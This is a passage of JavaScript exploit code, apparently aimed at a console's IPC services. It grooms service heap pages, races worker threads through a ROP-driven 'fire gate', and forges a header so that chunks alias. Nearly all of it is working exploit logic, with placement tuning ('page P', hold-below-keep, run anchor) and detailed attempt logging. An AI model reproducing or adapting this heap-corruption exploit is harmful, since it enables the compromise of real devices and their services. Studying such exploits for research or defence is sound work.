                const guardDone = countLaunched(prepared.signal, DONE_GUARD_BASE, WAVE_GUARDS);
                const commitDone = prepared.commit
                    ? Number(read8(prepared.signal + BigInt(DONE_COMMIT))) & 0xff : 0;

                if (guardDone > 0) {
                    fireReason = "guard-completed";
                } else if (commitDone !== 0) {
                    fireReason = "hold-closed";
                }

                break;
            }

            /* Same event-wait race as the drainers: a guard that registers after the single
             * signal sleeps out its 5 s timeout, so the gate is re-signalled each slice. */
            call_rop(F_SignalToAddress,
                     prepared.signal + BigInt(GATE_GROUP_RELEASED), 1n, 0n, 0x7FFFFFFFn);
            call_rop(F_Sleep, FIRE_POLL_NS);
        }

        if (fireLaunched !== WAVE_GUARDS && !fireReason) {
            fireReason = "guards-never-launched";
        }

        if (fireReason) {
            write8(prepared.triggerSource, 0n);
            note("The fire gate refused (" + fireReason + "), the shot is not spent");
        }

        call_rop(F_SignalToAddress, prepared.signal + BigInt(FIRE_GATE), 1n, 0n, 0x7FFFFFFFn);

        const waited = waitForWaveGate(prepared.signal + BigInt(DONE_TRIGGER));
        /*
         * The commit's tail, in payload slices of 200 us: measured from here it is the part of
         * the hold that outlived the shot, which is the number that says whether the lead sits
         * inside the window or past it.
         */
        const hold = prepared.commit
            ? waitForWaveGate(prepared.signal + BigInt(DONE_COMMIT)) : 0;
        /*
         * The commit's own verdict, read per attempt. The single "Committing the dirty file" line after the
         * loop reads the frame the last attempt left, which hid whether the first attempt's
         * writes and cmd 10 actually went through.
         */
        const attemptCommit = prepared.commit ? {
            firstWrite: Number(readFrameResult(prepared.commit.frame,
                                               prepared.commit.writeFirst)) >>> 0,
            lastWrite: Number(readFrameResult(prepared.commit.frame,
                                              prepared.commit.writeLast)) >>> 0,
            send: Number(readFrameResult(prepared.commit.frame,
                                         prepared.commit.sendStep)) >>> 0,
            hold: frameHold(prepared.commit, prepared.commit.tickBefore,
                            prepared.commit.tickAfter)
        } : null;
        /*
         * The trigger's own verdict, read per attempt the same way. The seven copy requests
         * share one packet whose only re-patch is the length word, and a request packet carries
         * its service reply after one send -- the same law that killed the commit's write
         * burst (w1=0x0, wN=0x25a0b). If it holds here, the second through seventh requests
         * never reach the service and the forged header keeps its 0x42 filler where it needs
         * zeros: the readback could never have aliased, whatever f or parking. The expected
         * healthy read is a transport 0 for every send.
         */
        const attemptTrigger = prepared.trigger ? {
            copies: prepared.trigger.copySendIndexes.map(index =>
                Number(readFrameResult(prepared.trigger.frame, index)) >>> 0),
            accounting: prepared.trigger.accountingSendIndexes.map(index =>
                Number(readFrameResult(prepared.trigger.frame, index)) >>> 0)
        } : null;
        /*
         * Per-handler completion, in the commit's clock. Each armed worker's frame ends with a
         * tick sampled after its rename's reply; printed relative to the burst's start, the
         * numbers say which race a lost drainer lost: a completion under holdUs finished while
         * the writes still ran (the queue never held it), one past holdUs only lost to the
         * hold's length. The guards bracket the trigger's copy, so their completions give the
         * copy's arrival window too.
         */
        const commitTickBefore = prepared.commit
            ? readFrameResult(prepared.commit.frame, prepared.commit.tickBefore) : 0n;

        function describeDoneTicks(handlers, prefix) {
            return handlers.map((handler, index) => {
                /* The frame lives on the handler's worker, not on the handler itself: the
                 * first version read worker.frame off the guard objects and crashed the
                 * sweep's first attempt (log 104702, undefined + BigInt). */
                const tick = readFrameResult(handler.worker.frame, handler.tickDone);

                if (!(tick > 0n) || !(tick > commitTickBefore)) {
                    return prefix + index + ":?";
                }

                return prefix + index + ":" +
                    Math.round(ticksToUs(tick - commitTickBefore));
            }).join(",");
        }

        const attemptDoneTicks = describeDoneTicks(attemptDrainers, "d") + "," +
            describeDoneTicks(waveGuards, "g");
        const joined = active.map(worker => {
            const rc = waitRawThread(worker.handle, 2000000000n, prepared.waitBuf);

            if (rc === 0) {
                closeRawThread(worker.handle);
            }

            return rc === 0 ? 1 : 0;
        });

        const after = sampleFree(readerSession, packet);
        const accounting = waited > 0
            ? prepared.accounting.map(buffer => parseCounterReply(buffer))
            : prepared.accounting.map(() => failure("trigger", "no accounting reply"));
        const reported = accounting.map(reply => reply.ok ? base.free - reply.free : null);
        /* Whether the attempt charged a page is the one per-attempt read the counter can give:
         * a page in band means the guards or the drainers carved, a low charge means they were
         * served from the free list and nothing new was carved. */
        const attemptDose = reported.some(charge => charge !== null &&
            GATE_BANDS.some(band => charge >= band[0] && charge <= band[1]));
        const readbackAfter = readbackBefore
            ? measureReadbackFanout(readbackEntries, prepared.readbackBufs)
            : null;
        const verdicts = readbackAfter
            ? readbackAfter.map((readback, index) =>
                classifyReadback(readbackBefore[index], readback)) : [];
        const aliasedCount = verdicts.filter(item => item === "aliased").length;
        const hit = aliasedCount === 1 ? verdicts.indexOf("aliased") : -1;
        let verdict = "skipped";

        if (aliasedCount === 1) {
            verdict = "aliased";
        } else if (aliasedCount > 1) {
            /* More than one entry aliased means several spans share the forged key, which the
             * geometry cannot explain; the fork calls the same state placementUncertain. */
            verdict = "uncertain";
        } else if (verdicts.length > 0) {
            /*
             * Only a changed read poisons the attempt. An unreadable entry -- one storage
             * whose read failed -- says nothing about the others, and a single failure must
             * not abort the sweep again the way it did in the 11-handle era.
             */
            verdict = verdicts.some(item => item === "changed") ? "corrupted" : "original";
        }

        /*
         * A zero completion byte at the snapshot is a handler that had not returned yet, so
         * its chunks were still allocated when the trigger's copy took its own. The guards'
         * bytes come first, then the drainers', in the order the trigger copied them.
         */
        const parkedGuards = waveGuards.filter((guard, index) =>
            (Number(read8(prepared.parkedBuf + BigInt(index))) & 0xff) === 0).length;
        const parkedDrainers = attemptDrainers.filter(drainer =>
            (Number(read8(prepared.parkedBuf + BigInt(WAVE_GUARDS + drainer.index))) & 0xff) === 0)
            .length;
        const parked = parkedGuards + parkedDrainers;
        const joinedAll = joined.every(item => item === 1);

        const adjacency = judgeAdjacency({
            releaseBytes: applyBytes,
            churnBytes,
            cloneBytes: cloneCost,
            charges: reported,
            parkedCount: parked,
            expectedParked: plan.totalWorkers,
            firstAttempt: step === 0
        });

        if (adjacency.verdict === "refused") {
            geometryTally.refused[adjacency.premise] =
                (geometryTally.refused[adjacency.premise] || 0) + 1;
        } else {
            geometryTally[adjacency.verdict]++;
        }

        let decision = decideSweepAction({
            readback: verdict,
            parkedCount: parked,
            expectedParked: plan.totalWorkers,
            retriesLeft
        });

        if (!joinedAll) {
            decision = {action: "abort", reason: "a wave worker did not join"};
        }

        /*
         * Per worker, not just counts: which one still had its completion byte at zero when the
         * trigger copied (so its chunks were live), and the raw first word of its reply. The
         * guards send a bare 0x301 rename, so their packet holds a raw reply, not a CMIF box;
         * the word is logged as it reads, and a value uniform across the seven is what says all
         * seven sends came back in the same shape. A rename that silently failed would show up
         * here first.
         */
        const waveWorkers = [
            ...waveGuards.map(item => ({item, slot: item.index, label: "g" + item.index})),
            ...attemptDrainers.map(item =>
                ({item, slot: WAVE_GUARDS + item.index, label: "d" + item.index}))
        ];
        const doneText = waveWorkers.map(entry =>
            entry.label + ":" + (Number(read8(prepared.parkedBuf + BigInt(entry.slot))) & 0xff))
            .join(",");
        const replyText = waveWorkers.map(entry =>
            entry.label + ":0x" + (Number(read32(entry.item.packet)) >>> 0).toString(16)).join(",");

        const writeEnds = nulWrites(TRIGGER_ALIAS_PREFIX).map(item => item.end);
        const writesText = writeEnds.map((end, index) => {
            const slot = prepared.writeReplies + BigInt(index * WRITE_REPLY_BYTES);
            const magic = Number(read32(slot)) >>> 0;
            const result = Number(read32(slot + 8n)) >>> 0;

            return "e" + end + ":" + magic.toString(16) + "/" + result.toString(16);
        }).join(",");

        const sweepText = [
            "Sweeping f=" + fTry,
            "repeat=" + repeat + "/" + SWEEP_ATTEMPTS_PER_F,
            "drainers=" + attemptDrainers.length + "/" + parkedDrainers,
            "guards=" + waveGuards.length + "/" + parkedGuards,
            "parked=" + parked + "/" + plan.totalWorkers,
            "done=" + doneText,
            "replyRaw=" + replyText,
            "writes=" + writesText,
            "readback=" + verdict,
            "geometry=" + (adjacency.verdict === "proven" ? "proven" :
                adjacency.verdict + ":" + adjacency.premise),
            "free=" + (after.ok && attemptStart.ok ? signedHex(after.free - attemptStart.free) : "?"),
            "dose=" + (attemptDose ? "page" : "chunks"),
            "action=" + decision.action,
            "charges=" + reported.map(charge =>
                charge === null ? "?" : signedHex(charge)).join(","),
            "holdUs=" + (hold * 200),
            "doneUs=" + attemptDoneTicks,
            attemptCommit
                ? "w1=0x" + attemptCommit.firstWrite.toString(16) +
                " wN=0x" + attemptCommit.lastWrite.toString(16) +
                " send=0x" + attemptCommit.send.toString(16) +
                " hold=" + attemptCommit.hold
                : "commit=none",
            attemptTrigger
                ? "trig=" + attemptTrigger.copies.map(code =>
                    "0x" + code.toString(16)).join(",") +
                " acct=" + attemptTrigger.accounting.map(code =>
                    "0x" + code.toString(16)).join(",")
                : "trig=none"
        ].join(" ");

        note(sweepText);

        lastAttempt = {fTry, repeat, plan, verdict, hit, aliasedCount, reported, waited, hold, commitLaunched,
            after, readbackAfter, verdicts, fireLaunched, fireAttempts, drainersLaunched,
            drainAttempts, joined, joinedAll, parked, parkedGuards, parkedDrainers,
            decision, attemptDrainers, attemptCommit, attemptTrigger, adjacency};

        /* The terminal case: the walk reached the largest composition it can build and the
         * readback still reads original. That is not "f is too high" any more, it is the
         * range's end, and the free list is longer than the drainers can absorb. */
        if (decision.action === "advance" && step >= (SWEEP_MAX_F + 1) * SWEEP_ATTEMPTS_PER_F - 1) {
            decision.reason = "the range is exhausted at f=" + SWEEP_MAX_F +
                ": the free list is longer than the drainers can absorb";
        }

        if (decision.action === "retry") {
            retriesLeft--;
            step--;
        } else if (decision.action !== "advance") {
            break;
        }
    }

    if (!lastAttempt) {
        note("Composing the sweep: no attempt could be composed");

        return {kick, last: base};
    }

    const {verdict, hit, aliasedCount, reported, waited, hold, commitLaunched, after, readbackAfter,
        verdicts, fireLaunched, fireAttempts, drainersLaunched, drainAttempts, joined,
        parked, plan, decision, attemptDrainers} = lastAttempt;
    const triggerState = triggerTelemetry(prepared);

    /*
     * A trigger that never finished left its packets holding the request, not a reply, so
     * they are not parsed: cmifReply would read the descriptor block as a result word.
     */
    const replies = guards.map(guard => describeWaveReply(guard.packet));

    note("Checking the wave's stage: trigger done=" + waited +
        " guards=" + (Number(read8(prepared.signal + BigInt(DONE_GUARD_BASE))) & 0xff) + "/" +
        (Number(read8(prepared.signal + BigInt(DONE_GUARD_BASE + 8))) & 0xff) +
        " drainers=" + attemptDrainers.map(drainer =>
        Number(read8(prepared.signal + BigInt(DRAIN_DONE_BASE + drainer.index * 8))) & 0xff)
        .join(",") +
        " trigger=" + (Number(read8(prepared.signal + BigInt(DONE_TRIGGER))) & 0xff));

    const refusedText = Object.entries(geometryTally.refused)
        .map(([premise, count]) => premise + ":" + count).join(",");

    note("Judging the geometry: proven=" + geometryTally.proven +
        " refused=" + (refusedText || "none") +
        " unread=" + geometryTally.unread +
        (geometryTally.proven > 0 && hit < 0
            ? " -- a proven miss points at the page above the release" : ""));

    note("Sweep verdict: f=" + plan.f + " action=" + decision.action +
        " reason=" + decision.reason);

    note("Releasing the wave's page: close=" + signedHex(closeBytes) +
        " kick=" + signedHex(kickBytes) + " chunks=" + block.length +
        " closes=" + closeFailures + "/" + block.length +
        " kick-open=" + kickLabel + "/1");

    const packets = prepared.accounting.map(buffer => {
        const reply = cmifReply(buffer);
        const at = Number(reply.data);

        return "result=" + hex(Number(reply.result) >>> 0) + " start=" + hex(at) +
            " c0=" + hex(Number(read64(buffer + BigInt(at))) >>> 0) +
            " c5=" + hex(Number(read64(buffer + BigInt(at + 40))) >>> 0);
    });

    note("Reading the wave's packets: " + packets.join(" | "));

    /*
     * Every sample is taken after the shot, so the largest one is the live set the copy landed
     * in: four guard chunks alone mean the trigger carved its slab, a page and five chunks mean
     * the shot took the fifth chunk of a fresh one.
     */
    const strongest = reported.filter(charge => charge !== null)
        .reduce((best, charge) => (best === null || charge > best ? charge : best), null);
    const pathByte = Number(read8(prepared.triggerSource)) & 0xff;

    /*
     * A zero completion byte at the snapshot is a rename that had not returned yet, so its two
     * chunks were still allocated when the trigger's copy took its own. The guards' snapshot
     * bytes come first, then the drainers', in the order the trigger copied them.
     */
    note("Counting the parked requests: " + parked + "/" + plan.totalWorkers +
        " guards=" + prepared.guards.map((guard, index) =>
        Number(read8(prepared.parkedBuf + BigInt(index))) & 0xff).join(",") +
        " drainers=" + prepared.drainers.map((drainer, index) =>
        Number(read8(prepared.parkedBuf + BigInt(WAVE_GUARDS + index))) & 0xff).join(","));
    note("Measuring the shot: post=" + (strongest === null ? "?" : signedHex(strongest)) +
        " aim=" + hex(TRIGGER_AIM) + " path=" + hex(TRIGGER_PATH_BYTES));
    note("Passing the fire gate: fire=" + fireLaunched + "/" + WAVE_GUARDS + "@" + fireAttempts +
        " drainers=" + drainersLaunched + "/" + attemptDrainers.length + "@" + drainAttempts +
        " charges=" + reported.map(charge =>
        charge === null ? "?" : signedHex(charge)).join(",") +
        " path=" + (pathByte === 0 ? "blanked" : hex(pathByte)) +
        " band=" + GATE_BANDS.map(band =>
        signedHex(band[0]) + ".." + signedHex(band[1])).join("|"));
    note("Checking the dose: charge=" + reported.map(charge =>
        charge === null ? "?" : signedHex(charge)).join(",") +
        " dose=" + (reported.some(charge => charge !== null &&
            GATE_BANDS.some(band => charge >= band[0] && charge <= band[1])) ?
        "in-band" : "off-band") +
        " replies=" + replies.join(",") +
        " waiting=" + waited + " joined=" + joined.join("/"));

    if (prepared.commit) {
        note("Committing the dirty file: launched=" + commitLaunched +
            " started=" + (Number(read8(prepared.signal + BigInt(START_COMMIT))) & 0xff) +
            " done=" + (Number(read8(prepared.signal + BigInt(DONE_COMMIT))) & 0xff) +
            " tailSlices=" + hold + " tailUs=" + (hold * 200) +
            " reply=" + describeWaveReply(prepared.commitPacket) +
            " head=" + packetHead(prepared.commitPacket) +
            " send=0x" + (Number(readFrameResult(prepared.commit.frame, prepared.commit.sendStep)) >>> 0).toString(16) +
            " hold=" + frameHold(prepared.commit, prepared.commit.tickBefore, prepared.commit.tickAfter) +
            " armMs=" + prepared.armCommitMs);
    }

    if (prepared.pad && padHandle) {
        note("Reading the pad worker: reply=" + describeWaveReply(prepared.padPacket) +
            " started=" + (Number(read8(prepared.signal + BigInt(START_PAD))) & 0xff) +
            " done=" + (Number(read8(prepared.signal + BigInt(DONE_PAD))) & 0xff));
    }

    await log("Triggering the copy: " + triggerState +
        " reply=" + describeWaveReply(prepared.triggerPacket) +
        " readback=" + verdict +
        " hit=" + hit +
        " aliased=" + aliasedCount +
        "/" + verdicts.length +
        " changed=" + verdicts.filter(item => item === "changed").length +
        "/" + verdicts.length +
        " control=" + (readbackAfter ? readbackAfter[0].control : "?") +
        " alias=" + (readbackAfter ? readbackAfter[0].alias : "?"));

    /*
     * Diagnostic only: the same commit, from the payload thread, right after the wave. Its
     * duration says whether the dirty data was still hot when the wave's commit ran, and its
     * result says whether the file system accepts the commit at this point. It changes nothing
     * in the window: the shot has already been fired.
     */
    const afterStarted = Date.now();
    const afterCommit = prepared?.commitHandle ? ipcCommit(prepared.commitHandle) : -1;
    const afterMs = Date.now() - afterStarted;

    note("Committing again after the wave: commit=0x" + (Number(afterCommit) >>> 0).toString(16) +
        " ms=" + afterMs);

    /*
     * The head-return probe, described at RUN_HEAD_RETURN_PROBE. Three samples around a
     * window and a region-B demand: the window delta says whether frames alone return a
     * class-42 page (they do for class 2, WAVE-21), the demand delta says whether a carve
     * bigger than a page materialises the deferred returns. Both reading zero means class 42
     * pins its slab pages; any -0x1000 step is a page coming back.
     */
    if (RUN_HEAD_RETURN_PROBE && prepared.commitFile) {
        const probeBefore = sampleFree(readerSession, packet);

        await waitMs(HEAD_PROBE_WINDOW_MS);

        const probeWindow = sampleFree(readerSession, packet);
        const probePacket = allocPage(0x2000);
        const probeSource = allocPage(0x5000);

        if (probePacket && probeSource) {
            buildWritePacket(probePacket, probeSource, COMMIT_FILE_BYTES, 0x4000);
            sendIPC(prepared.commitFile, probePacket);
        }

        await waitMs(HEAD_PROBE_WINDOW_MS);

        const probeAfter = sampleFree(readerSession, packet);
        const windowDelta = probeBefore.ok && probeWindow.ok ? probeWindow.free - probeBefore.free : null;
        const demandDelta = probeWindow.ok && probeAfter.ok ? probeAfter.free - probeWindow.free : null;

        note("Probing the head after the wave: before=" + (probeBefore.ok ? hex(probeBefore.free) : "?") +
            " window=" + (windowDelta === null ? "?" : signedHex(windowDelta)) +
            " demand=" + (demandDelta === null ? "?" : signedHex(demandDelta)) +
            " after=" + (probeAfter.ok ? hex(probeAfter.free) : "?") +
            " wrote=" + (probePacket && probeSource ? "yes" : "no"));
    }

    return {kick, last: after.ok ? after : base};
}

/*
 * How many of one population a single session can hold before the service refuses. The cap is
 * per session, not global: the reservation groups open a fresh session for every 59 cmd-1200
 * objects, which is how the reference holds thousands of them. Anything we want to hold in
 * bulk therefore costs a session, not just an object.
 */
function planGroom(entryFree) {
    const pagesFree = Math.floor(entryFree / EXPECTED_PAGE_BYTES);
    const slack = entryFree - pagesFree * EXPECTED_PAGE_BYTES;
    const spanPages = Math.ceil(ORDER.targets * TARGET_BYTES_ESTIMATE / EXPECTED_PAGE_BYTES);

    return {
        entryFree,
        pagesFree,
        slack,
        alignObjects: Math.ceil(slack / 0x20),
        spanPages,
        keepPages: 1 + spanPages + GROOM_TAIL_PAGES
    };
}

/*
 * The hold, shared by both chains: everything above the keep is consumed and held, so the
 * free the wave sees is the keep and nothing else. The late chain computes its keep from
 * the plan (P plus the span's pages plus the tail); the early chain keeps the wave's own
 * slack (GROOM_TAIL_PAGES, unchanged until the wave is re-parametrized, REDESIGN §6). The
 * bulk is capped by the caller's remaining light slots -- a shortfall only leaves free ABOVE
 * the keep, and the wave's floor is a minimum, not a target.
 */
async function holdBelowKeep({arena, readerSession, packet, keepBytes, slotsLeft, label}) {
    const beforeHold = sampleFree(readerSession, packet);
    const holdBytes = beforeHold.ok ? Math.max(0, beforeHold.free - keepBytes) : 0;
    const bulkObjects = Math.min(Math.floor(holdBytes / BULK_OBJECT_BYTES), Math.max(0, slotsLeft));
    const remainBytes = holdBytes - bulkObjects * BULK_OBJECT_BYTES;
    const fineObjects = Math.max(0, Math.min(Math.floor(remainBytes / 0x20), PAGE_OBJECTS));

    note(label + ": planning free=" + (beforeHold.ok ? hex(beforeHold.free) : "?") +
        " keep=" + hex(keepBytes) +
        " hold=" + hex(holdBytes) +
        " bulk=" + bulkObjects + " fine=" + fineObjects);

    const hold = [];
    const bulkScheduling = borrowThreadScheduling();

    if (bulkObjects > 0 && bulkScheduling) {
        const bulkEntries = await batchOpenLights(arena, bulkObjects, bulkScheduling);

        for (const light of bulkEntries) {
            hold.push(light);
        }
    } else {
        for (let index = 0; index < bulkObjects; index++) {
            const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

            if (!opened.ok) {
                note("PIPELINE: " + label + " " + index + " failed result=" + hex(opened.result));
                break;
            }

            hold.push({session: arena.session, object: opened.object});
        }
    }

    const fine = fineObjects > 0 ? openBurst(arena, packet, fineObjects) : null;
    const held = sampleFree(readerSession, packet);

    /* The hold is the one step that can starve everything after it: below the floor the
     * reservation burst dies part way and the run is wasted. The caller decides the exit. */
    if (held.ok && held.free < GROOM_FLOOR_BYTES) {
        return {ok: false, stage: "floor", detail: "held free " + hex(held.free) +
                " below " + hex(GROOM_FLOOR_BYTES), hold, fine, held, bulk: bulkObjects, fineObjects};
    }

    return {ok: true, hold, fine, held, bulk: bulkObjects, fineObjects};
}

/*
 * The early-victim placement, the EARLY_VICTIM chain (REDESIGN-VICTIME-TOT.md §4-§5). The
 * placement law is the late chain's own, one level earlier: the boundary light's fresh slab
 * starts exactly at P + 0x1000 when P is the last page carved before it, the anchor keeps
 * that slab alive through the boundary's close, and the victim's open takes the boundary's
 * chunk back -- chunk 0, at P + 0x1000, the position the aim writes into (nameVictim's law).
 *
 * THE ORDER, from ALLOC-55's law: the hold runs FIRST. The lake (~400 chunks, ~3 Mo, the
 * same whatever the crossing) is a fixed tax on any chain that wants its edge crossed, and
 * the window cannot pay it and keep the wave's slack -- but the hold pays it BY
 * CONSTRUCTION, eating everything above the keep while doing its day job, the trim. The
 * coarse frames and the front-batch release of the earlier shape are gone: the frames
 * measured at the server's own ~70 lights a second (0.9 s per 64-light batch), so they
 * bought JS-thread time, not throughput, and the hold owns the lake now.
 *
 * Here P is the synchronizer's page, carved at the head of what the hold left: the hold's
 * lights ate cached chunks (no pages), so the head did not move, and under the freeze the
 * only class-51 page carve that can follow the apparatus is the fine phase's boundary --
 * its slab IS the head, P + 0x1000. The spawn's serial getentry is absent on purpose:
 * outside the late chain's pre-dried context it
 * never carved (ALLOC-52, carve=0x0 movers empty, three boots).
 *
 * The window: each pass eats the supply -- the hold's echo plus the faucet -- with the
 * settle's recycled returns metering the runway, the multi-anchor covers the faucet's coin
 * flip at the boundary, and the recycle's delta is the gate -- a page-sized reading says
 * every holder missed and the boundary's slab went back to the buddy (nameVictim's "check"), so
 * that victim closes and the window retries. The one hazard the freeze cannot remove is the
 * unpausable resistant thread carving between the apparatus and the boundary; the late chain
 * carried the same exposure across a longer window and its placement held, and the readback
 * is the verdict that says so.
 *
 * On any exit the caller receives every array it must release, success or miss: the shared
 * cleanup closes them all.
 */
async function runEarlyVictimPlacement({readerSession, packet, arena, step, windowArenas = [],
    population = []}) {
    const mixLights = [];
    let last = sampleFree(readerSession, packet);
    let synchronizer = null;
    let single = null;
    let children = null;

    /* EXP-POP-01: the window runs on its own session when one was opened for it. The
     * rotation hands a fresh arena to the pass that follows a teardown; without one, the
     * window keeps the main arena and the per-object closes, exactly as before. */
    let windowIndex = 0;
    let windowArena = windowArenas.length > 0 ? windowArenas[windowIndex] : arena;

    /*
     * The hold FIRST, the lake's payment (ALLOC-55): eating everything above the keep
     * is the hold's day job, and the lake (~400 chunks, whatever the crossing) is what it
     * eats on the way down. The keep is the wave's own slack, unchanged until the wave is
     * re-parametrized (REDESIGN §6). The hold's lights are cached serves -- no pages -- so
     * the buddy's head does not move, and the apparatus below carves P at the head of
     * what the hold left.
     */
    /*
     * The keep pays for the pressure. The population runs after the hold, so its bytes come out
     * of the room the window needs to reach a front: measured at 175 cached lights and no front
     * on the 14:40 runs, 22 lights short of the pre-population 195. Raising the hold's stop by
     * exactly the population's cost leaves the window the room it had before the pressure.
     */
    const class2Arenas = Math.ceil(PRESSURE_PAGES * PAGE_OBJECTS / BULK_OBJECT_LIMIT);
    const groupArenas = Math.ceil(PRESSURE_GROUPS * 59 / BULK_OBJECT_LIMIT);
    const pressureKeepBytes = PRESSURE_PAGES * EXPECTED_PAGE_BYTES + class2Arenas * SESSION_BYTES +
        PRESSURE_GROUPS * GROUP_PAGE_BYTES + groupArenas * SESSION_BYTES;
    /*
     * The keep, derived: the dose first, the room as the flexible half. `doseKeep` is what keeps
     * the hold's meal at EARLY_HOLD_DOSE_LIGHTS; `roomFloor` is the lowest keep that still leaves
     * the window a room, and it wins only when the heap cannot pay both.
     */
    const doseKeepBytes = (last.ok ? last.free : 0) - EARLY_HOLD_DOSE_LIGHTS * LIGHT_BYTES_ESTIMATE;
    const roomFloorBytes = MIX_FINE_FLOOR_BYTES + pressureKeepBytes + EARLY_APPARATUS_BYTES +
        EARLY_WINDOW_ROOM_MIN_LIGHTS * LIGHT_BYTES_ESTIMATE;
    const holdKeepBytes = Math.max(doseKeepBytes, roomFloorBytes);

    if (roomFloorBytes > doseKeepBytes) {
        note("The keep is room-bound: entry " + (last.ok ? hex(last.free) : "?") +
            " cannot pay both the " + EARLY_HOLD_DOSE_LIGHTS + "-light dose and the " +
            EARLY_WINDOW_ROOM_MIN_LIGHTS + "-light minimum room; the dose shrinks to ~" +
            (last.ok ? Math.floor((last.free - roomFloorBytes) / LIGHT_BYTES_ESTIMATE) : "?") +
            " lights");
    }

    const held = await holdBelowKeep({arena, readerSession, packet, keepBytes: holdKeepBytes,
        slotsLeft: BULK_OBJECT_LIMIT, label: "Holding below the keep"});

    if (!held.ok) {
        return {ok: false, stage: "hold", detail: held.detail,
            synchronizer: null, single: null, children: null, victim: null,
            mixLights, hold: held.hold, fine: held.fine, last: held.held};
    }

    await step("Holding below the keep", held.held, "bulk=" + held.hold.length + "/" + held.bulk +
               " fine=" + (held.fine?.ok ? held.fine.objects.length : 0) + "/" + held.fineObjects +
               " keep=" + hex(holdKeepBytes));
    last = held.held;

    /*
     * The gap and the pressure, after the hold and before P. The order is the hold's: its stop is
     * a byte level (the keep), so a population taken before it eats the room the hold needs to
     * pay the lake, the hold opens nothing, and the window drills a refilled cache without ever
     * reaching a front (measured 2026-12-10, three runs, 135 cached lights each). Taken after,
     * the lake is already paid and the population only removes the extents the front would
     * otherwise prefer.
     */
    const built = await buildGapAndPressure(readerSession, packet, step);

    if (!built.ok) {
        return {ok: false, stage: "population", detail: built.detail,
            synchronizer: null, single: null, children: null, victim: null,
            mixLights, hold: held.hold, fine: held.fine, last};
    }

    population.push(...built.live);

    /*
     * 5e. The apparatus page P, at the head of what the hold left. The bracket settles, so the
     * delta is the carve's own: one page, 0x1000. A chunk-sized reading would mean the head
     * still had a page's worth of free slots and P never left the slab it was in.
     */
    const carved = await settleBracket(readerSession, packet,
                                       () => openBurst(arena, packet, PAGE_OBJECTS));
    synchronizer = carved.result;

    if (!synchronizer.ok) {
        return {ok: false, stage: "synchronizer", detail: synchronizer.detail,
            synchronizer: null, single: null, children: null,
            victim: null, mixLights, hold: [], fine: null, last};
    }

    const apparatusHeld = settledSample(carved.after);

    await step("Carving page P", apparatusHeld, "objects=" + synchronizer.objects.length +
               " settled=" + describeSettledBytes(carved.bytes, EXPECTED_PAGE_BYTES) +
               " [" + describeSettle(carved.before) + " -> " + describeSettle(carved.after) + "]");
    last = apparatusHeld;

    /*
     * The retire: only the permanent keeps P, and its 127 freed chunks stay inside P's page.
     * The bracket settles both ends, so the delta belongs to the retire alone: 127 chunks,
     * 0xfe0. A page-sized reading would say the slab went back instead, and the page the wave
     * releases with it.
     */
    const retired = await settleBracket(readerSession, packet, () => {
        let closed = 0;

        for (let index = 0; index < PAGE_OBJECTS; index++) {
            if (index === ORDER.synchronizerPermanent) {
                continue;
            }

            if (closeDomainObjectNow(synchronizer.session, synchronizer.objects[index], packet) === 0) {
                closed++;
            }
        }

        return closed;
    });
    /* A close frees, so its settled delta is negative: the bracket subtracts the after-level
     * from the before-level, and the 127 chunks landing raise the free. */
    const retireExpected = -(PAGE_OBJECTS - 1) * OBJECT_BYTES;
    const pageP = settledSample(retired.after);

    await step("Retiring page P's temporaries", pageP, "retired=" + retired.result + "/" +
               (PAGE_OBJECTS - 1) +
               " permanent=" + hex(synchronizer.objects[ORDER.synchronizerPermanent]) +
               " settled=" + describeSettledBytes(retired.bytes, retireExpected) +
               " [" + describeSettle(retired.before) + " -> " + describeSettle(retired.after) + "]");
    last = pageP;

    /*
     * The single: one more chunk off whatever the class-2 head is. It costs 0x20 whether the
     * chunk comes back from P's freed slots or from a freshly carved page -- a page carve and
     * one chunk out of it also net a chunk -- so it says the slab serves, never which slab.
     * The fill below is the witness that the slots being taken are P's own. Kept as a log line
     * and a held object, with no claim attached.
     */
    const singleBracket = await settleBracket(readerSession, packet, () => openBurst(arena, packet, 1));
    single = singleBracket.result;

    await step("Probing page P's free slots", settledSample(singleBracket.after),
               "settled=" + (singleBracket.bytes === null ? "unread" : hex(singleBracket.bytes)) +
               " [" + describeSettle(singleBracket.before) + " -> " +
               describeSettle(singleBracket.after) + "]");
    last = settledSample(singleBracket.after);

    /*
     * The fill: the 127 children take the retire's freed slots back, so the settled delta must
     * be exactly 0xfe0. A page-sized reading would mean the children carved a page of their
     * own and P's slab is not the one being filled.
     */
    const filled = await settleBracket(readerSession, packet,
                                       () => openBurst(arena, packet, ORDER.synchronizerFill));
    children = filled.result;

    if (!children.ok) {
        return {ok: false, stage: "children", detail: children.detail,
            synchronizer, single, children: null,
            victim: null, mixLights, hold: held.hold, fine: held.fine, last};
    }

    const fillExpected = ORDER.synchronizerFill * OBJECT_BYTES;
    const filledSample = settledSample(filled.after);

    await step("Filling page P", filledSample, "children=" + children.objects.length +
               " settled=" + describeSettledBytes(filled.bytes, fillExpected) +
               " [" + describeSettle(filled.before) + " -> " +
               describeSettle(filled.after) + "]");
    last = filledSample;

    /*
     * The run anchor: two class-13 groups take the three-page run P leaves above itself, so
     * the prime's ~90 returned three-page blocks cannot be the head the front carves. The
     * first group absorbs the class-13 chunks the game already left free (measured 2026-12-11:
     * 59, one slab's worth and no page); the second then has to carve, and the bin-3 head it
     * takes is the run. The second group's 59 objects are one slab exactly (0x2FF0 of 0x3000)
     * and stay open through the prime; closing it afterwards returns the run as the last
     * three-page block before the window. The first group is closed right after the second
     * opens: its chunks are the stock, not pages, so freeing them cannot move the three-page
     * bin. The opens are skipped when the ceiling cannot take both: the run is then
     * unprotected and the miss is a placement miss, not a silent one.
     */
    let runAnchor = null;

    if (EARLY_RUN_ANCHOR) {
        const beforeFirst = sampleFree(readerSession, packet);
        const firstGroup = liveSessions + 2 > SESSION_CEILING
            ? {ok: false, arenas: [], objects: [], detail: "the session ceiling is reached"}
            : await openGroups(packet, 1);
        const afterFirst = sampleFree(readerSession, packet);
        let secondGroup = {ok: false, arenas: [], objects: [], detail: "the first group was not opened"};

        if (firstGroup.ok) {
            secondGroup = liveSessions + 1 > SESSION_CEILING
                ? {ok: false, arenas: [], objects: [], detail: "the session ceiling is reached"}
                : await openGroups(packet, 1);
        }

        const afterSecond = sampleFree(readerSession, packet);

        if (firstGroup.ok && secondGroup.ok) {
            closePopulation(firstGroup.arenas);
            runAnchor = secondGroup;
            note("Holding the run anchor: groups=2 objects=" +
                (firstGroup.objects.length + secondGroup.objects.length) +
